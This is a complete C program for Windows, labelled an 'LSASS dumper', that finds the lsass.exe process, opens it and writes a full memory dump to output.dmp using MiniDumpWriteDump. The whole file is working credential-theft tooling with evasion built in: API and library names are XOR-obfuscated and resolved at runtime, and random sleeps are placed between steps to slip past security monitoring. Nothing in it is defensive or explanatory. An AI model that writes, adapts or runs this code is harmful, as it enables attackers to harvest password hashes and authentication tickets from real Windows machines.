#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <time.h>

void xor_decode(char* data, size_t len, char key) {
    for (size_t i = 0; i < len; i++) {
        data[i] ^= key;
    }
}

typedef BOOL(WINAPI* MiniDumpWriteDump_t)(HANDLE, DWORD, HANDLE, int, void*, void*, void*);
typedef HANDLE(WINAPI* pCreateToolhelp32Snapshot_t)(DWORD, DWORD);
typedef BOOL(WINAPI* pProcess32FirstW_t)(HANDLE, LPPROCESSENTRY32W);
typedef BOOL(WINAPI* pProcess32NextW_t)(HANDLE, LPPROCESSENTRY32W);
typedef HANDLE(WINAPI* pOpenProcess_t)(DWORD, BOOL, DWORD);
typedef HANDLE(WINAPI* pCreateFileA_t)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef HMODULE(WINAPI* pLoadLibraryA_t)(LPCSTR);
typedef FARPROC(WINAPI* pGetProcAddress_t)(HMODULE, LPCSTR);
typedef BOOL(WINAPI* pCloseHandle_t)(HANDLE);

void random_sleep(int min_ms, int max_ms) {
    int duration = min_ms + rand() % (max_ms - min_ms + 1);
    Sleep(duration);
}

DWORD getPID(pCreateToolhelp32Snapshot_t pSnap, pProcess32FirstW_t pFirst, pProcess32NextW_t pNext) {
    printf("[*] Segment 1: Taking process snapshot...\n");

    PROCESSENTRY32W entry;
    entry.dwSize = sizeof(entry);
    DWORD pid = 0;

    HANDLE snapshot = pSnap(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create process snapshot. Error: %lu\n", GetLastError());
        return 0;
    }

    random_sleep(500, 1500);

    if (pFirst(snapshot, &entry)) {
        do {
            wchar_t enc[] = { L'l'^0x55, L's'^0x55, L'a'^0x55, L's'^0x55, L's'^0x55, L'.'^0x55, L'e'^0x55, L'x'^0x55, L'e'^0x55, 0 };
            for (int i = 0; i < 9; i++) enc[i] ^= 0x55;

            if (_wcsicmp(entry.szExeFile, enc) == 0) {
                wprintf(L"[+] Found LSASS: %s (PID: %lu)\n", entry.szExeFile, entry.th32ProcessID);
                pid = entry.th32ProcessID;
                break;
            }
        } while (pNext(snapshot, &entry));
    } else {
        printf("[-] Process32FirstW failed. Error: %lu\n", GetLastError());
    }

    pCloseHandle_t pClose = (pCloseHandle_t)GetProcAddress(GetModuleHandleA("kernel32.dll"), "CloseHandle");
    if (pClose) pClose(snapshot);

    random_sleep(500, 1500);

    return pid;
}

int main() {
    srand((unsigned int)time(NULL));
    printf("[*] Starting LSASS dumper...\n");

    // XOR key
    const char key = 0x55;

    // Encoded strings
    char k32[] = { 'k'^key, 'e'^key, 'r'^key, 'n'^key, 'e'^key, 'l'^key, '3'^key, '2'^key, '.'^key, 'd'^key, 'l'^key, 'l'^key, 0 };
    char snap[] = { 'C'^key, 'r'^key, 'e'^key, 'a'^key, 't'^key, 'e'^key, 'T'^key, 'o'^key, 'o'^key, 'l'^key, 'h'^key, 'e'^key, 'l'^key, 'p'^key, '3'^key, '2'^key, 'S'^key, 'n'^key, 'a'^key, 'p'^key, 's'^key, 'h'^key, 'o'^key, 't'^key, 0 };
    char first[] = { 'P'^key, 'r'^key, 'o'^key, 'c'^key, 'e'^key, 's'^key, 's'^key, '3'^key, '2'^key, 'F'^key, 'i'^key, 'r'^key, 's'^key, 't'^key, 'W'^key, 0 };
    char next[] = { 'P'^key, 'r'^key, 'o'^key, 'c'^key, 'e'^key, 's'^key, 's'^key, '3'^key, '2'^key, 'N'^key, 'e'^key, 'x'^key, 't'^key, 'W'^key, 0 };
    char open[] = { 'O'^key, 'p'^key, 'e'^key, 'n'^key, 'P'^key, 'r'^key, 'o'^key, 'c'^key, 'e'^key, 's'^key, 's'^key, 0 };
    char file[] = { 'C'^key, 'r'^key, 'e'^key, 'a'^key, 't'^key, 'e'^key, 'F'^key, 'i'^key, 'l'^key, 'e'^key, 'A'^key, 0 };
    char load[] = { 'L'^key, 'o'^key, 'a'^key, 'd'^key, 'L'^key, 'i'^key, 'b'^key, 'r'^key, 'a'^key, 'r'^key, 'y'^key, 'A'^key, 0 };
    char getp[] = { 'G'^key, 'e'^key, 't'^key, 'P'^key, 'r'^key, 'o'^key, 'c'^key, 'A'^key, 'd'^key, 'd'^key, 'r'^key, 'e'^key, 's'^key, 's'^key, 0 };
    char dbg[]  = { 'd'^key, 'b'^key, 'g'^key, 'h'^key, 'e'^key, 'l'^key, 'p'^key, '.'^key, 'd'^key, 'l'^key, 'l'^key, 0 };
    char mini[] = { 'M'^key, 'i'^key, 'n'^key, 'i'^key, 'D'^key, 'u'^key, 'm'^key, 'p'^key, 'W'^key, 'r'^key, 'i'^key, 't'^key, 'e'^key, 'D'^key, 'u'^key, 'm'^key, 'p'^key, 0 };
    char dump[] = { 'o'^key, 'u'^key, 't'^key, 'p'^key, 'u'^key, 't'^key, '.'^key, 'd'^key, 'm'^key, 'p'^key, 0 };

    // Decode all
    xor_decode(k32, sizeof(k32) - 1, key);
    xor_decode(snap, sizeof(snap) - 1, key);
    xor_decode(first, sizeof(first) - 1, key);
    xor_decode(next, sizeof(next) - 1, key);
    xor_decode(open, sizeof(open) - 1, key);
    xor_decode(file, sizeof(file) - 1, key);
    xor_decode(load, sizeof(load) - 1, key);
    xor_decode(getp, sizeof(getp) - 1, key);
    xor_decode(dbg, sizeof(dbg) - 1, key);
    xor_decode(mini, sizeof(mini) - 1, key);
    xor_decode(dump, sizeof(dump) - 1, key);

    printf("[*] Decoded dump path: %s\n", dump);

    // Load kernel32.dll
    HMODULE hK32 = LoadLibraryA(k32);
    if (!hK32) {
        printf("[-] LoadLibraryA(%s) failed. Error: %lu\n", k32, GetLastError());
        return 1;
    }
    printf("[+] Segment 2: Loaded %s\n", k32);

    // Resolve functions
    pCreateToolhelp32Snapshot_t pSnap = (pCreateToolhelp32Snapshot_t)GetProcAddress(hK32, snap);
    pProcess32FirstW_t pFirst = (pProcess32FirstW_t)GetProcAddress(hK32, first);
    pProcess32NextW_t pNext = (pProcess32NextW_t)GetProcAddress(hK32, next);
    pOpenProcess_t pOpen = (pOpenProcess_t)GetProcAddress(hK32, open);
    pCreateFileA_t pFile = (pCreateFileA_t)GetProcAddress(hK32, file);
    pLoadLibraryA_t pLoad = (pLoadLibraryA_t)GetProcAddress(hK32, load);
    pGetProcAddress_t pGet = (pGetProcAddress_t)GetProcAddress(hK32, getp);
    pCloseHandle_t pClose = (pCloseHandle_t)GetProcAddress(hK32, "CloseHandle");

    if (!pSnap || !pFirst || !pNext || !pOpen || !pFile || !pLoad || !pGet || !pClose) {
        printf("[-] Failed to resolve all required functions.\n");
        return 1;
    }
    printf("[+] Segment 3: Successfully resolved all required functions.\n");

    random_sleep(500, 1500);

    DWORD pid = getPID(pSnap, pFirst, pNext);
    if (!pid) {
        printf("[-] Failed to get LSASS PID\n");
        return 1;
    }

    random_sleep(500, 1500);

    printf("[*] Segment 4: Attempting to open LSASS...\n");
    HANDLE hProc = pOpen(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!hProc) {
        printf("[-] OpenProcess failed. Error: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] Segment 5: Successfully opened LSASS handle.\n");

    random_sleep(500, 1500);

    HANDLE hOut = pFile(dump, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hOut == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create output file. Error: %lu\n", GetLastError());
        pClose(hProc);
        return 1;
    }
    printf("[+] Segment 6: Dump file created.\n");

    random_sleep(500, 1500);

    HMODULE hDbg = pLoad(dbg);
    if (!hDbg) {
        printf("[-] Failed to load dbghelp.dll. Error: %lu\n", GetLastError());
        pClose(hOut);
        pClose(hProc);
        return 1;
    }
    printf("[+] Segment 7: Loaded dbghelp.dll.\n");

    random_sleep(500, 1500);

    MiniDumpWriteDump_t pDump = (MiniDumpWriteDump_t)pGet(hDbg, mini);
    if (!pDump) {
        printf("[-] Failed to resolve MiniDumpWriteDump. Error: %lu\n", GetLastError());
        pClose(hOut);
        pClose(hProc);
        return 1;
    }
    printf("[*] Segment 8: Dumping LSASS...\n");

    BOOL success = pDump(hProc, pid, hOut, 2, NULL, NULL, NULL);
    if (success) {
        printf("[+] Segment 9: Dump completed successfully! Output: %s\n", dump);
    } else {
        printf("[-] Dump failed. Error: %lu\n", GetLastError());
    }

    pClose(hOut);
    pClose(hProc);

    return 0;
}
